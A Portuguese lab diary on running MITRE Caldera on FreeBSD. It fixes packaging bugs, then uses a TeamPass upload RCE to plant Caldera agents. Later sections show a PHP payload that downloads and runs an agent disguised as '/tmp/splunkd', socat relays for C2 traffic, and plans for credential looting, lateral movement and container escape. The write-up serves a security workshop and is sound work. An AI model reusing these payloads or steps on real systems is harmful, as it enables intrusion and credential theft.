# Primeira execução real do Caldera no FreeBSD — bugs encontrados e correções

> **Diário da pesquisa**, publicado com edições mínimas (sem credenciais e sem caminhos pessoais). IPs e caminhos são os do lab original da palestra (FreeBSD em 192.168.122.215; BSDCorp em 192.168.150.43 e, depois, 192.168.122.43). No lab criado pelo `lab.sh`, o FreeBSD é 192.168.77.10 e a BSDCorp é 192.168.77.20. Arquivos internos citados e não publicados ficaram como registro histórico.

Este arquivo documenta, com comandos e saídas reais, a primeira tentativa de colocar o Caldera para rodar de fato na VM do lab (FreeBSD 15.1-RELEASE, `192.168.122.215`), seguindo o que `config_freebsd.md` e `config_caldera.md` descreviam a partir da documentação. Quatro problemas reais apareceram no caminho, nenhum deles previsível só lendo Makefile/pkg-message/docs — todos só ficaram visíveis rodando de verdade. Cada um é registrado como **fonte: teste próprio, laboratório, 2026-09-27** (ver `referencias.md`), já que não existe documentação oficial cobrindo nenhum deles.

> **Nota de revisão (07/11/2026):** o agente `manx` implantado nas seções 6–7 foi um **primeiro teste com o agente errado** — contato TCP cru, que não executa abilities (ver 8.1). O agente da operação é o **`sandcat`** (seção 8.2). As menções a `manx` nas seções 6–8 são registro histórico desse teste; os binários `manx.go-*` da seção 2 permanecem como fato do port FreeBSD (o `pkg-message` gera os payloads dos dois agentes).

## 1. O disco da VM era pequeno demais

Antes até de chegar ao Caldera, `pkg install security/caldera` falhou com `checksum mismatch` disfarçado por um erro genérico: o pool ZFS raiz estava com **96% de uso (143 MB livres de 4,50 GB)** mesmo sem nada do Caldera instalado ainda — a imagem oficial do FreeBSD (`FreeBSD-15.1-RELEASE-amd64-zfs.qcow2.xz`) vem com um disco virtual de só **6 GB** (`gpart show vtbd0`: partição `freebsd-zfs` de 5.0G), e o Caldera sozinho precisa de mais de 2 GiB só para as ~234 dependências do pacote. Isso não é uma falha de configuração — é o tamanho real de disco que a imagem oficial do FreeBSD Project traz por padrão para VM-IMAGES, documentado apenas pelo próprio tamanho do arquivo publicado (ver `config_freebsd.md`, "Pontos a validar").

**Correção**, feita com a VM ligada (resize ao vivo, sem desligar):

No host (libvirt/KVM), redimensionar o disco virtual:

```sh
virsh -c qemu:///system blockresize <nome-da-vm> vda 40G
```

Dentro do guest FreeBSD, o kernel já enxerga o novo tamanho (`diskinfo -v /dev/vtbd0` passa a mostrar 40G); falta crescer a partição e o pool:

```sh
gpart resize -i 4 vtbd0      # a partição freebsd-zfs; confirme o índice com "gpart show vtbd0" antes
zpool online -e zroot vtbd0p4
```

Resultado: `zpool list` passou de `4.50G` (143M livres) para `38.5G` (34,1G livres). `df -h /` confirmou `37G` de tamanho, `33G` disponíveis.

## 2. `go build` falha com "Permission denied" — o binário `go` não existe

O port `security/caldera` instala `go125` (via `USES= go:run`), mas os scripts que o próprio pacote instrui a rodar no pós-instalação — `plugins/manx/update-shells.sh` e `plugins/sandcat/update-agents.sh` — chamam o comando **`go`** (sem versão) diretamente:

```sh
$ cat /usr/local/www/caldera/plugins/manx/update-shells.sh
#!/bin/sh
cwd=$(pwd)
cd shells
GOOS=windows go build -o ../payloads/manx.go-windows -ldflags="-s -w" manx.go
GOOS=linux   go build -o ../payloads/manx.go-linux   -ldflags="-s -w" manx.go
GOOS=darwin  go build -o ../payloads/manx.go-darwin  -ldflags="-s -w" manx.go
GOOS=freebsd go build -o ../payloads/manx.go-freebsd -ldflags="-s -w" manx.go
cd $cwd
```

Só existe `/usr/local/bin/go125` (symlink para `../go125/bin/go`); não há `/usr/local/bin/go`. Rodando o script como o usuário de sistema `caldera` (`su -m caldera -c "..."`), o erro reportado foi:

```
update-shells.sh: go: Permission denied
```

"Permission denied" em vez de "not found" é enganoso: a causa não é permissão do próprio `go`, e sim que `su -m` (preserva o ambiente de quem chama, aqui `root`) herda o `PATH` de root, que inclui `/root/bin` (inexistente). Como `/root` tem permissão `0700` e o usuário `caldera` não consegue nem estatar esse diretório, a busca de comando no `/bin/sh` do FreeBSD aborta com `EACCES` no primeiro componente de `PATH` inacessível, em vez de continuar procurando e reportar "not found" no final. A causa raiz real, porém, é simples: **`go` (sem versão) genuinamente não existe** — mesmo com um `PATH` limpo (`/usr/local/bin:/usr/bin:/bin`), sem `/root/bin`, o resultado é `go: not found`.

**Correção**: criar o symlink que o port não cria:

```sh
ln -s go125 /usr/local/bin/go
```

Depois disso, rodando os dois scripts como `caldera` com `PATH` explícito (evitando o `/root/bin` herdado) e as variáveis `GOCACHE`/`GOMODCACHE` apontando para `/tmp/caldera/.cache` e `/tmp/caldera/.vendor` (conforme o `pkg-message`):

```sh
su -m caldera -c 'cd /usr/local/www/caldera/plugins/manx && \
  env -i PATH=/usr/local/bin:/usr/bin:/bin HOME=/tmp/caldera \
  GOCACHE=/tmp/caldera/.cache GOMODCACHE=/tmp/caldera/.vendor \
  sh update-shells.sh'
```

Resultado real, confirmado por arquivo (não só exit code 0): os quatro binários de payload do Manx foram gerados, incluindo o alvo FreeBSD:

```
$ ls -la /usr/local/www/caldera/plugins/manx/payloads/
-rwxr-xr-x  1 caldera caldera 6107840 manx.go-darwin
-rwxr-xr-x  1 caldera caldera 6017326 manx.go-freebsd
-rwxr-xr-x  1 caldera caldera 6033592 manx.go-linux
-rwxr-xr-x  1 caldera caldera 6196224 manx.go-windows
```

O mesmo procedimento para `update-agents.sh` (Sandcat) gerou os cinco binários esperados (incluindo `darwin-arm64`):

```
$ ls -la /usr/local/www/caldera/plugins/sandcat/payloads/
-rwxr-xr-x  1 caldera caldera 7469680 sandcat.go-darwin
-rwxr-xr-x  1 caldera caldera 7007778 sandcat.go-darwin-arm64
-rwxr-xr-x  1 caldera caldera 7328046 sandcat.go-freebsd
-rwxr-xr-x  1 caldera caldera 7368888 sandcat.go-linux
-rwxr-xr-x  1 caldera caldera 7580672 sandcat.go-windows
```

**Conclusão importante para a palestra**: isso responde, com evidência direta, a uma pergunta que estava em aberto em `perguntas-e-ideias.md` (seção B) — os agentes Manx e Sandcat **compilam nativamente para FreeBSD sem nenhuma adaptação de código**, a partir de um host de build FreeBSD. O único obstáculo era um symlink ausente no empacotamento do port, não uma limitação real do Go ou dos agentes.

## 3. `server.py` não sobe — falta a dependência `py312-rich`

Ao rodar `service caldera start` pela primeira vez, o serviço não permanecia de pé (`service caldera status` respondia "caldera is not running" e o pidfile não existia). O log (`/var/log/caldera.log`) mostrava:

```
Traceback (most recent call last):
  File "/usr/local/www/caldera/server.py", line 5, in <module>
    from rich.console import Console
ModuleNotFoundError: No module named 'rich'
```

`pkg info | grep -i rich` confirmou que **nenhum pacote com "rich" no nome estava instalado**, apesar de `server.py` importar esse módulo logo na quinta linha do arquivo — ou seja, o port declara uma lista grande de dependências Python (`py312-aiohttp`, `py312-cryptography`, `py312-numpy`, etc., conforme `config_freebsd.md`) mas **não inclui `py312-rich`**, que é uma dependência obrigatória e imediata do próprio `server.py`. `pkg search rich` confirmou que o pacote existe no repositório (`py312-rich-15.0.0`), só não estava listado como dependência do port.

**Correção**:

```sh
pkg install -y py312-rich
```

Depois disso, `service caldera start` avançou para além do import e carregou plugins com sucesso (ver item 4 abaixo para o próximo obstáculo).

## 4. Crash ao subir: `OSError: [Errno 51] Network is unreachable`

Com `py312-rich` instalado, o `server.py` avançava bem mais longe — habilitava todos os plugins (`response`, `debrief`, `stockpile`, `manx`, `atomic`, `magma`, `sandcat`, `training`, `access`, `compass`, `fieldmanual`) — mas então travava com este traceback, sempre no mesmo ponto:

```
File "/usr/local/www/caldera/server.py", line 100, in run_tasks
  loop.run_until_complete(event_svc.fire_event(exchange="system", queue="ready"))
File "/usr/local/www/caldera/app/service/event_svc.py", line 83, in fire_event
  async with websockets.connect(uri) as websocket:
...
OSError: [Errno 51] Network is unreachable
```

Investigando o código-fonte instalado (`app/service/event_svc.py`), a URI usada nessa chamada vem literalmente de:

```python
self.ws_uri = 'ws://{}'.format(self.get_config('app.contact.websocket'))
```

E `conf/default.yml` (tanto o oficial quanto o instalado pelo port) declara:

```yaml
app.contact.websocket: 0.0.0.0:7012
```

Ou seja: ao terminar de subir, o próprio servidor tenta **se conectar a si mesmo** via WebSocket para disparar um evento interno ("ready"), usando `0.0.0.0:7012` como endereço de destino — não como endereço de bind. `0.0.0.0` é um endereço de wildcard/"qualquer interface" válido para *escutar* (`bind()`), mas não é um endereço roteável para *conectar* (`connect()`).

Por que isso nunca aparece documentado como problema? Porque no Linux, o kernel trata historicamente uma chamada `connect()` para `0.0.0.0` como um atalho para `127.0.0.1` (comportamento legado de compatibilidade dos sockets BSD originais, mantido no Linux por retrocompatibilidade). O FreeBSD, mais próximo da semântica original e estrita de sockets BSD, **não reproduz esse atalho**: `connect()` para `0.0.0.0` retorna `ENETUNREACH` ("Network is unreachable") de verdade. É uma diferença de comportamento de kernel entre Linux e FreeBSD, não um bug do FreeBSD — e é exatamente o tipo de detalhe que só aparece rodando o software de verdade numa VM FreeBSD, nunca só lendo a documentação (que foi escrita e testada quase sempre em Linux).

**Tentativa 1 (não funcionou): `conf/local.yml`**. A documentação oficial ("Plugin Library") descreve `conf/local.yml` como o lugar recomendado para sobrepor configurações sem editar `default.yml`. Criei `/usr/local/www/caldera/conf/local.yml` com `app.contact.websocket: 127.0.0.1:7012` e reiniciei o serviço — o crash persistiu, idêntico. Inspecionando `server.py`, não há nenhuma referência a `local.yml` no código-fonte instalado — ou seja, **para esta versão/porta, o `local.yml` não é carregado automaticamente pelo servidor principal**, ao contrário do que a documentação insinua (pode se aplicar só a outro mecanismo, como plugins individuais, não confirmado). Este é outro achado a registrar: não confiar cegamente em `conf/local.yml` para overrides de `app.contact.*` sem testar.

**Correção que funcionou**: editar diretamente `conf/default.yml`, trocando o endereço de auto-conexão para loopback:

```sh
sed -i.bak 's/app.contact.websocket: 0.0.0.0:7012/app.contact.websocket: 127.0.0.1:7012/' \
  /usr/local/www/caldera/conf/default.yml
```

(O `host: 0.0.0.0` e `port: 8888` gerais, usados para *escutar* a interface web, continuam corretos como estão — só o endereço de auto-conexão interna precisava mudar.)

## Resultado final: smoke test completo

Depois das quatro correções, `service caldera start` subiu limpo:

```
2026-09-27 16:46:44 INFO  All systems ready.  server.py:104

 ██████╗ █████╗ ██╗     ██████╗ ███████╗██████╗  █████╗
██╔════╝██╔══██╗██║     ██╔══██╗██╔════╝██╔══██╗██╔══██╗
██║     ███████║██║     ██║  ██║█████╗  ██████╔╝███████║
██║     ██╔══██║██║     ██║  ██║██╔══╝  ██╔══██╗██╔══██║
╚██████╗██║  ██║███████╗██████╔╝███████╗██║  ██║██║  ██║
 ╚═════╝╚═╝  ╚═╝╚══════╝╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝
```

`sockstat -4 -l` confirmou dois sockets do processo `caldera`/`python3.12`: `127.0.0.1:7012` (o websocket interno, agora em loopback) e `*:8888` (a interface web/API, como configurado). Um `curl` local em `http://127.0.0.1:8888/` retornou o HTML da UI Magma. Login via API com as credenciais padrão documentadas (`POST /enter` com `red`/`admin`) devolveu `HTTP 302` (sucesso); a chamada autenticada seguinte a `GET /api/v2/agents` devolveu `HTTP 200` com `[]` (nenhum agente implantado ainda, como esperado nesta etapa).

O log também mostrou uma série de avisos `WARNING Ability referenced in adversary ... but not found` durante a carga do plugin `stockpile` — isso é um problema de consistência de dados nos perfis de adversário padrão que vêm com o plugin (referências a UUIDs de abilities que não existem no pacote instalado), não relacionado a FreeBSD nem a nenhuma das quatro correções acima; não impediu o servidor de subir, mas é bom saber que esses avisos aparecem e não são causados por nada que fizemos.

## 5. Call-home do agente não chega: as redes do BSDCorp e do FreeBSD são ilhas libvirt isoladas

**Contexto**: validando o RCE do TeamPass (ver `bsdcorp/caso-de-uso.md`, passo 2), subi um `exploit.php` via `POST /sources/upload.files.php` que baixa e executa o agente Sandcat (a tradução PHP do one-liner de deploy do Caldera). O upload e a execução funcionaram — mas **nenhum agente apareceu no painel**. Fonte: teste próprio, laboratório, 2026-10-26.

**O RCE funcionou; o call-home é que morreu.** O log do container `teampass-web` (`docker logs`) prova a execução:

```
POST /sources/upload.files.php?index.php      → 200
GET  /files/exploit.php                         → 500
PHP Fatal error: Undefined constant "STDERR" in /var/www/html/files/exploit.php:17
```

O `GET` no arquivo enviado **executou PHP** (RCE confirmado: a pasta `/var/www/html/files/` é servida como PHP). O crash na linha 17 é o `fwrite(STDERR, ...)` do branch de erro do download — ou seja, o `curl` do agente para `http://0.0.0.0:8888/file/download` **falhou** (e, de quebra, `STDERR` não existe sob php-fpm/SAPI web, só no CLI, então o próprio tratamento de erro aborta). É o mesmo tema do item 4: `0.0.0.0` não é endereço de destino roteável. No payload, `$server`/`$socket` precisam apontar para o Caldera real.

**Mas trocar para `192.168.122.215` (o IP do FreeBSD) não basta — o alvo não tem rota até lá.** O agente roda *dentro* do TeamPass, então o endereço tem de ser alcançável de lá. Medições reais:

```sh
# de DENTRO do container teampass-web (redes bridge do Docker: 172.18/172.19/172.20.x)
$ docker exec teampass-web ping -c2 192.168.122.215   → 100% packet loss
$ docker exec teampass-web curl -m5 .../file/download  → http_code=000   # sem rota

# do HOST Debian (bsdcorp, 192.168.150.43)
$ ip route get 192.168.122.215   → 192.168.122.215 via 192.168.150.1 dev enp1s0
$ ping -c2 192.168.122.215        → 100% packet loss, +2 errors
$ bash -c 'echo > /dev/tcp/192.168.122.215/8888'  → Connection refused
```

A rota existe (sai `via 192.168.150.1`, que é a Arch/host de desenvolvimento), mas volta `Connection refused`/ICMP rejeitado. **Causa**: a Arch tem interface nas duas redes libvirt — `virbr-emp` = `192.168.150.1/24` (rede do BSDCorp) e `virbr0` = `192.168.122.1/24` (rede do FreeBSD/Caldera) — e `net.ipv4.ip_forward` já está `1`, mas o libvirt instala por padrão regras REJECT na cadeia FORWARD que **isolam uma rede virtual da outra**. Da Arch eu alcanço o Caldera (`curl http://192.168.122.215:8888/` → `200`); de uma rede para a outra, não. Isso resolve a pendência de topologia que estava em aberto (ver lista abaixo): as duas redes são ilhas por desenho do libvirt, não por acidente.

**O que o alvo *consegue* alcançar é `192.168.150.1`** (a Arch, na própria rede do BSDCorp) — confirmado de dentro do container:

```sh
$ docker exec teampass-web ping -c2 192.168.150.1   → 0% packet loss
```

### Correção A (usada — relay socat na Arch, reversível, sem mexer em firewall)

Na Arch, que alcança as duas redes, subir um encaminhador TCP para as duas portas de contato do Caldera:

```sh
socat TCP-LISTEN:8888,bind=192.168.150.1,reuseaddr,fork TCP:192.168.122.215:8888 &
socat TCP-LISTEN:7010,bind=192.168.150.1,reuseaddr,fork TCP:192.168.122.215:7010 &
```

E no `exploit.php`, apontar o agente para o relay em vez de `0.0.0.0`:

```php
$server = "http://192.168.150.1:8888";
$socket = "192.168.150.1:7010";
```

Caminho do call-home: agente (no TeamPass) → `192.168.150.1` (socat na Arch) → `192.168.122.215` (Caldera no FreeBSD). Desfaz com `kill` nos dois `socat`.

**Ressalva importante ao ler o painel**: como o contato TCP (7010) também passa pela Arch, o Caldera vê o agente vindo do IP **`192.168.150.1`** (o socat), **não do IP real do TeamPass** (`192.168.150.43`/container). Para validação de RCE tanto faz — o que se prova é que o código executou e chamou de volta —, mas é preciso saber disso ao interpretar a origem/`paw` do agente no Magma: o IP de origem é o do relay, não o do host comprometido.

### Correção B (alternativa — liberar o FORWARD no libvirt)

Em vez do relay, liberar o encaminhamento entre `virbr-emp` e `virbr0` na Arch (regras ACCEPT na FORWARD, nos dois sentidos) e aí o agente usa `192.168.122.215` direto, com origem real. Mais "correto" em termos de rede, mas mexe em iptables e o libvirt pode recriar as regras REJECT ao reiniciar a rede/serviço — por isso o relay (A) foi preferido para a validação pontual.

### Notas sobre o próprio payload PHP (independentes da rede)

Três ajustes que o payload precisa para rodar sob php-fpm, além do endereço:

- **Sem `STDERR`**: no SAPI web essa constante não existe (é só do CLI). Usar `error_log(...)` + `http_response_code(...)`, não `fwrite(STDERR, ...)`.
- **Executar em background**: o agente Sandcat beacona em loop infinito; com `passthru` síncrono o worker php-fpm (e a resposta HTTP) ficam presos para sempre. Rodar com `nohup ... &` e retornar na hora.
- **Caminho absoluto gravável**: o cwd do worker php-fpm não é garantido; escrever o binário em `/tmp/splunkd` (absoluto) em vez de relativo.

## 6. Deploy do agente via RCE funcionou — o bloqueio final era o firewalld (guest→host)

**Contexto**: continuação direta da seção 5. Lá o relay socat foi montado, mas o agente nunca chegou a ser confirmado. Nesta rodada o deploy do agente **manx** via o RCE do TeamPass foi levado até o fim: o `GET` do payload retornou `ok` e o agente ficou com o contato TCP vivo contra o Caldera FreeBSD. Quatro erros nossos no caminho, todos só visíveis testando de verdade. Fonte: teste próprio, laboratório, 2026-10-27.

### Os erros, em ordem

1. **`$server = http://0.0.0.0:8888`** — herdado do one-liner padrão do Caldera. `0.0.0.0` não é endereço de destino roteável (mesmo tema da seção 4). Já tratado na seção 5.

2. **`$server = http://192.168.122.215:8888` (IP do Caldera FreeBSD, direto)** — *parece* o certo, mas é **inalcançável de dentro do alvo**. O agente roda dentro do container TeamPass (redes Docker 172.x, no host Debian `192.168.150.43`), e as redes libvirt do BSDCorp (`192.168.150.0/24`) e do FreeBSD (`192.168.122.0/24`) são ilhas isoladas (seção 5). De dentro do container, `192.168.122.215` dá `Connection refused`/sem rota → `curl_exec` falha → branch `download_failed` → `HTTP 502`.

   O destino TEM que ser o relay em `192.168.150.1` (a Arch, única máquina nas duas redes):

   ```sh
   socat TCP-LISTEN:8889,bind=192.168.150.1,reuseaddr,fork TCP:192.168.122.215:8888   # download HTTP
   socat TCP-LISTEN:7011,bind=192.168.150.1,reuseaddr,fork TCP:192.168.122.215:7010   # contato TCP
   ```

3. **Descasamento de porta: payload em `150.1:8889`, relay subido em `150.1:8890`** — erro bobo entre versões do payload; o `curl` batia numa porta sem listener → `download_failed`. Corrigido alinhando payload e relay na **8889**.

4. **O bloqueio real — firewalld rejeita guest→host, e a abertura runtime é volátil**. Mesmo com a porta certa, continuava `download_failed`. O diagnóstico foi feito **de dentro do container, usando o próprio RCE** (subindo um `diag.php` que testa conectividade de lá):

   ```
   ping 192.168.150.1       → 0% packet loss       (ICMP passa — engana)
   tcp  192.168.150.1:8889  → Connection refused    (errno 111)
   tcp  192.168.150.1:7011  → Connection refused
   tcp  192.168.150.1:8888  → Connection refused    (ate o Caldera de pesquisa, que escuta em 0.0.0.0:8888)
   tcp  192.168.150.1:53    → OPEN                   (DNS)
   tcp  192.168.150.1:22    → OPEN                   (SSH)
   ```

   `virbr-emp` (bridge da rede `150.x`) está na zona **`libvirt`** do firewalld, que por padrão só libera **DNS (53) e DHCP (67)** de guest→host; qualquer outra porta volta REJECT (`icmp-port-unreachable` → "Connection refused"). ICMP passa, por isso o `ping` dava falsa sensação de alcance. O tráfego do container sai NAT'd pelo Debian `150.43` e bate nessa zona.

   **Pegadinha extra**: abrir com `firewall-cmd --add-port` **sem `--permanent` é runtime-only e volátil** — um reload do firewalld (disparado pelo libvirt ao mexer na rede) apaga a regra e volta pro REJECT. Capturamos isso ao vivo: num instante a `8889` estava `OPEN`, segundos depois `Connection refused`, enquanto `53`/`22` (permanentes) seguiam abertas. É a instabilidade que a seção 5 já tinha previsto ("o libvirt pode recriar as regras REJECT").

### A correção que funcionou

Abrir as portas do relay na zona `libvirt`, **permanente** (não runtime), e recarregar:

```sh
sudo firewall-cmd --permanent --zone=libvirt --add-port=8889/tcp
sudo firewall-cmd --permanent --zone=libvirt --add-port=7011/tcp
sudo firewall-cmd --reload
# conferir NA ZONA CERTA:
sudo firewall-cmd --zone=libvirt --list-ports     # deve mostrar: 8889/tcp 7011/tcp
```

Atenção: conferir sempre `--zone=libvirt`. `firewall-cmd --list-all` sem `--zone` mostra a zona `public` (interfaces físicas `enp4s0`/`wlp5s0`), onde essas portas **nunca** vão aparecer — o que dá a falsa impressão de que "não ficou".

Payload final aponta para o relay (ver abas no Burp Repeater **"Caldera deploy 1-upload"** e **"2-trigger"**):

```php
$server  = "http://192.168.150.1:8889";
$socket  = "192.168.150.1:7011";
// baixa manx.go-linux via POST $server/file/download, grava /tmp/splunkd,
// roda em background: nohup /tmp/splunkd -http $server -socket $socket -contact tcp &
```

### Prova de que funcionou

Download do manx pelo relay (da Arch):

```
POST http://192.168.150.1:8889/file/download   (file:manx.go, platform:linux)
 → HTTP/1.1 200 OK, filename="manx.go-linux", 6.033.592 bytes   (bate com o binario compilado na secao 2)
```

Deploy ponta a ponta via o RCE (`GET /files/run7.php`):

```
HTTP/1.1 200 OK
ok
```

Agente vivo — contato TCP atravessando o relay, visto por `ss` na Arch:

```
ESTAB 192.168.150.1:7011  <- 192.168.150.43:49352   (socat)   alvo TeamPass abre o contato TCP
ESTAB 192.168.122.1:58356 -> 192.168.122.215:7010   (socat)   o mesmo socat repassa pro Caldera FreeBSD
```

### Ressalvas

- **Origem no painel**: como o contato passa pelo relay, o Caldera registra o agente vindo de `192.168.150.1` (o socat), não do IP real do alvo (`192.168.150.43`). Para validação de RCE é indiferente — prova-se que o código executou e chamou de volta —, mas é preciso saber ao ler o `paw`/origem no Magma.
- **A regra de firewall tem que ser permanente** — runtime não sobrevive aos reloads do libvirt.
- **Os relays socat são efêmeros** (subidos com `setsid`, somem num reboot da Arch). Para persistir, virar unit systemd/socat.
- **Caldera de pesquisa ocupa `0.0.0.0:8888` na Arch**: há uma segunda instância do Caldera (um checkout do código do apache/caldera usado em outra pesquisa) rodando na própria Arch, ligada a todas as interfaces. Por isso o relay do lab usa 8889/7011 (e não 8888/7010), e por isso `http://192.168.150.1:8888/` responde "Template 'index.html' not found" (o frontend magma desse checkout não foi buildado) — nada a ver com o lab FreeBSD.

## 7. Próximos passos — com o agente vivo dentro do BSDCorp

**Estado no momento deste teste**: agente `manx` (contato TCP) rodando como `uid=100(nginx)` **dentro do container `teampass-web`** (Docker, host Debian `192.168.150.43`), beaconando pro Caldera FreeBSD via relay. É um foothold **em container**, não no host Debian; esse `manx` foi o primeiro teste com o agente errado e, para a operação, foi substituído pelo **`sandcat`** (ver 8.2). Isso define o que vem a seguir.

1. **Fechar o smoke test do Caldera como plataforma (meta do workshop)**: criar uma **operação** no Magma usando esse agente e rodar um perfil de **Discovery/Hunter** do stockpile. É a pendência "rodar de fato uma operação de emulação" (ver `config_caldera.md`) — agora com um agente real pra executá-la. Mapear cada ability ao ATT&CK (T1082 System Information, T1057 Process Discovery, T1083 File/Directory Discovery, T1016 Network Config).
   - *Nota de agente*: para operações baseadas em abilities, o **sandcat** (54ndc47) é o agente padrão; o **manx** é mais um shell interativo via contato TCP. Vale subir um sandcat pelo mesmo payload (trocar `file:manx.go` por `file:sandcat.go` e usar contato HTTP em vez de `tcp`) pra ter o leque completo de abilities, mantendo o manx como shell.

2. **Enumeração de dentro do container (coleta de fatos / loot)**: OS e versão, usuários, variáveis de ambiente e configs do TeamPass — em especial as **credenciais do banco**. O DB do TeamPass é a joia: a cadeia inteira partiu do RCE do TeamPass, então provar acesso ao cofre de senhas é a história de impacto pro workshop. Olhar `/var/www/html`, segredos montados, `/proc/1/environ`.

3. **Mapear a vizinhança Docker**: o container tem 3 redes (`172.18/172.19/172.20.x`). Enumerar os outros containers/serviços do BSDCorp alcançáveis nessas redes (o DB do TeamPass e os demais serviços — ver `bsdcorp/`). Abre movimento lateral dentro do BSDCorp.

4. **Avaliar escape container→host Debian**: como o foothold é em container, alcançar o host `150.43` (ou outros hosts do BSDCorp) exige escape. **Enumerar** vetores primeiro (socket Docker exposto, montagens privilegiadas, capabilities, kernel) antes de qualquer tentativa.

5. **Estabilidade do canal (pré-requisito de operação longa)**: firewall já permanente; falta tornar os relays socat persistentes (unit systemd/socat), senão o agente perde contato num reboot da Arch.

6. **Narrativa ATT&CK ponta a ponta (workshop)**: a cadeia já cobre Initial Access (upload→RCE, T1190) → Execution (T1059) → Ingress Tool Transfer (T1105, o download do agente) → C2 (T1095, contato TCP). Os passos 1–4 somam Discovery, Credential Access e Lateral Movement — o arco completo de uma emulação.

## 8. Rodar a operação de emulação: do agente certo à captura de saída — três bugs reais

Smoke test da pendência "rodar de fato uma operação de emulação" (seção 7, item 1; `config_caldera.md`). Levou três correções, nenhuma visível só lendo docs. Fonte: teste próprio, laboratório, 2026-10-31.

### 8.1. `manx` não serve para operações baseadas em abilities: `executors` vazios

Com dois agentes **manx** (contato `tcp`) no grupo `red`, toda operação de Discovery dava **"0 decisions"** e todos os links `failed` com **pid 0**. Inspecionando a API (`GET /api/v2/agents`, autenticado com `red`/`admin` via `POST /enter`), os agentes manx registram assim:

```json
{"paw": "gupojy", "platform": "unknown", "executors": [], "contact": "unknown", "pid": 0, "trusted": true}
```

O planner casa uma ability com um agente por **plataforma + executor** (`sh` no linux). Um agente com `platform: unknown` e `executors: []` não casa com **nenhuma** das 12 abilities do perfil → o planner não tem o que tasquear → operação roda vazia. Confirma, com evidência direta, a nota da seção 7: **o manx é um reverse shell cru; para abilities é preciso o `sandcat`** (que reporta `platform: linux`, `contact: HTTP`, `executors: [sh, ...]`).

### 8.2. Deploy do `sandcat` via RCE: dois erros de payload

Subindo o sandcat pelo mesmo RCE do TeamPass (payload salvo em `bsdcorp/payloads/sandcat_deploy.php`), dois erros só apareceram rodando:

- **`ETXTBSY` ao reusar `/tmp/splunkd`**: esse caminho é o binário do **manx que já está em execução**. `curl -o /tmp/splunkd` sobre um executável rodando retorna **"Text file busy"** (`curl rc=23`) e deixa o manx antigo intacto — o `filesize` lido volta `6033592` (= `manx.go-linux`, seção 2), mascarando o erro. Correção: gravar num nome único (`/tmp/sc_<rand>`).

- **Flag de contato errada**: o sandcat usa **`-c2`** (default `"HTTP"`), **não** `-contact`. Passar `-contact HTTP` faz o pacote `flag` do Go abortar com `os.Exit(2)` (*"flag provided but not defined: -contact"*) — o agente morre no instante em que sobe, **antes de beaconar**, então nenhum sandcat registra (o PHP ainda retorna `ok`, pois o `exec(... &)` só dispara o processo). Fonte da flag: `plugins/sandcat/gocat/sandcat.go:22,38` (`c2Name = "HTTP"`, `flag.String("c2", c2Name, ...)`). Correção: HTTP é o default, então **não passar flag de c2**.

Com os dois ajustes, o `GET` do payload retornou `ok` e o agente `saawmu` apareceu com `contact: HTTP`, `platform: linux`, `alive/trusted`. A operação autônoma de Discovery passou a tasquear as abilities nele com `status success` e pid real.

### 8.3. Comando "success" mas **saída vazia**: `data/results/` é `root:wheel` e o serviço (`caldera`) não grava (`Errno 13`)

Com o sandcat executando (`whoami`, `groups`, `cut -d: -f1 /etc/passwd`, todos `success`, pid real), o **View Output** no Magma mostrava sempre **"Standard Output: Nothing to show"** e **"Facts: No facts collected"** — inclusive um `echo HELLO-CALDERA; id` manual voltou vazio, e `echo` nunca sai vazio. Logo, captura/armazenamento, não o comando.

**Investigação (API read-only, depois código-fonte, depois a VM):**

1. `GET /api/v2/operations/<id>/links/<link_id>/result` devolve `result: ''` (string vazia) para todos os links, apesar de cada link ter `output: True`.
2. No servidor (`app/api/v2/managers/operation_api_manager.py`), `result: ''` é exatamente o galho `except FileNotFoundError` — ou seja, **o arquivo `data/results/<link_id>` não existe**:

   ```python
   try:
       result = file_svc.read_result_file(link_id)
       return dict(link=..., result=result)
   except FileNotFoundError:
       return dict(link=..., result='')        # <- arquivo ausente → saída vazia
   ```

3. Mas `link.output == True` só é setado **depois** do agente mandar output (`app/service/contact_svc.py`): primeiro marca o flag, **depois** chama `write_result_file(...)` — e o bloco inteiro está num `try/except` que apenas **loga** a exceção. Então a escrita falha e é engolida:

   ```python
   if result.output or result.stderr:
       link.output = True                         # 1. agente mandou output
       ...
       file_svc.write_result_file(result.id, ...) # 2. ESTA escrita falha silenciosamente
   ```

**Causa na VM** (confirmada como root via `su`):

```sh
$ ls -ld /usr/local/www/caldera/data/results
drwxr-xr-x  2 root wheel 3 ... /usr/local/www/caldera/data/results      # dono root:wheel, modo 755

$ ps auxww | grep server.py
caldera  1112 ... /usr/local/bin/python3.12 /usr/local/www/caldera/server.py --insecure   # serviço roda como 'caldera'

$ grep -i "saving link" /var/log/caldera.log | tail
... saving link - [Errno 13]          # Permission denied, repetido a cada resultado
```

O `data/results/` é **`root:wheel` modo 755**; o serviço roda como **`caldera`**, que é "other" nesse diretório → **sem permissão de escrita** → cada `write_result_file` falha com **`[Errno 13]` (Permission denied)**. O comando executa e aparece como `success` (status e pid vivem em memória), mas o resultado nunca é persistido → leitura dá `FileNotFoundError` → UI mostra "Nothing to show". É um descasamento de empacotamento do port: o `.gitkeep` dentro do dir é `caldera:caldera`, mas o **diretório** ficou `root:wheel`.

**Correção** (reversível, sem restart — o processo grava no próximo resultado):

```sh
chown caldera:caldera /usr/local/www/caldera/data/results
chmod 750 /usr/local/www/caldera/data/results
# depois: drwxr-x---  2 caldera caldera ...
```

**Ressalva**: os links que já rodaram **antes** do fix ficam vazios para sempre (o resultado deles nunca foi gravado). Só comandos **novos** depois do `chown` têm saída e populam Facts.

### 8.4. O mesmo bug atinge TODOS os `data/*/`, não só `results/` — 500 ao criar adversary/ability pela UI (14/11/2026)

O fix de 8.3 corrigiu só `data/results/`. Ao tentar **criar um adversary pela UI** (`POST /api/v2/adversaries`), a API respondeu **500 Internal Server Error** — o servidor estourava ao *persistir* o profile. Causa: o descasamento de empacotamento do port vale para **todos** os subdiretórios de `data/`:

```sh
# como root via su (a VM não tem sudo nem doas; root tem senha vazia, `su` entra direto):
$ ls -ld /usr/local/www/caldera/data/*/
drwxr-xr-x  2 root    wheel   ... data/adversaries/   # e abilities, objectives, payloads,
drwxr-xr-x  2 root    wheel   ... data/sources/       #   planners, backup — todos root:wheel
drwxr-x---  2 caldera caldera ... data/results/       # único corrigido em 31/10
# prova direta (o que a API faz ao salvar o profile):
$ su -m caldera -c 'touch /usr/local/www/caldera/data/adversaries/_pt'  →  Permission denied
```

